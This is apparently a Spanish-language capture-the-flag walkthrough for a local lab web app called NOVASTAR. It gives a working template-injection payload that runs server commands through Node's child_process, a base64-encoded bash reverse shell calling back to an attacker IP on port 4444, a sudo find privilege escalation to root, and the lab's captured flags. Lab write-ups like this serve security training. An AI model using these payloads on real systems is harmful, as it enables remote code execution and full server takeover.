Arranca la máquina

```
sudo bash autodeploy.sh up
```

Cuando termines

```
sudo bash autodeploy.sh down
```

Abrir la página  

URL: `http://127.0.0.1:8080/`  

En Chrome, pulsa F12 → Elements y busca el footer.

![](<images/Pasted image 20261204131953.png>)

Inspeccionar peticiones  

En la pestaña Network, recarga la página y filtra por document.

![](<images/Pasted image 20261204132034.png>)

Anota los endpoints públicos: `/login`, `/register`, `/account`, `/dashboard`, `/u/:username`.

![](<images/Pasted image 20261204132144.png>)

En Burp, abre Proxy → Intercept → Off (para que el navegador envíe la petición).  

Completa el formulario de registro con cualquier dato y envía la petición `POST /register`.

![](<images/Pasted image 20261204132304.png>)

En Repeater, modifica el cuerpo para incluir la sonda:

```
username=neo&email=neo@vice.shore&display_name={{7*7}}&password=Horizon2027!
```

![](<images/Pasted image 20261204132415.png>)

Enviar → recibir 302 Found → Location: `/dashboard` y `cookie connect.sid=....`

![](<images/Pasted image 20261204132535.png>)

Con la cookie de sesión activa, abre en el navegador `http://127.0.0.1:8080/u/neo`.  

La community card muestra 49 (resultado de `{{7*7}}`).

![](<images/Pasted image 20261204132704.png>)

En Burp Repeater, crea una nueva petición `POST /account` (usar la cookie de sesión).

![](<images/Pasted image 20261204132824.png>)

Sustituye `display_name` por el gadget:

```
{{range.constructor("return(global.process.mainModule.require('child_process').execSync('id').toString())")()}}
```

Enviar → la respuesta debe contener el UID del proceso.

![](<images/Pasted image 20261204133046.png>)

Vuelve a `GET /u/neo`.

La tarjeta ahora muestra:

```
uid=1001(novastar-svc) gid=1001(novastar-svc) groups=1001(novastar-svc)
```

![](<images/Pasted image 20261204133253.png>)

Resultado: Se ha ejecutado `child_process.execSync('id')` en el servidor → RCE confirmada.

![](<images/Pasted image 20261204133340.png>)

Listener en el atacante 

```
nc -lvnp 4444
```

Payload codificado en base64 (para evitar problemas de comillas/espacios):

```
echo "bash -i >& /dev/tcp/TU_IP/4444 0>&1" | base64
```

![](<images/Pasted image 20261204154736.png>)

En Burp Repeater, crea `POST /account` (nuevamente usando la cookie).  

Cambia display_name por:

```
{{range.constructor("return(global.process.mainModule.require('child_process').execSync('echo <BASE64_STRING>|base64 -d|bash')")()}}
```

(Reemplaza `<BASE64_STRING>` por el valor obtenido).

```
{{range.constructor("return global.process.mainModule.require('child_process').execSync('echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjI0MS4xMzAvNDQ0NCAwPiYx|base64 -d|bash')")()}}
```

Enviar → el servidor ejecuta el comando y abre la conexión.

![](<images/Pasted image 20261204154905.png>)

En la terminal del atacante, netcat acepta y muestra:

```
novastar-svc@36fb11f9dc09:~$ 
```

Dentro de la shell como novastar-svc, ejecuta:

```
id                     
sudo -l             
```

![](<images/Pasted image 20261204155256.png>)

Usa el binario find como vector de GTFOBins (Sudo → Shell):

```
sudo /usr/bin/find . -maxdepth 0 -exec /bin/bash -p \;
```

![](<images/Pasted image 20261204155526.png>)

Verifica:

```
id   
cat /root/root.txt  
```

![](<images/Pasted image 20261204160342.png>)

```
NOVASTAR{4febd1cf98461cf523ba6c851b2f989e}

NOVASTAR{4f2b6c1e7386cba048266a76a7eaee62}
```

![](<images/Pasted image 20261204160903.png>)

![](<images/Pasted image 20261204161007.png>)

![](<images/Pasted image 20261204161233.png>)

![](<images/Pasted image 20261204161622.png>)
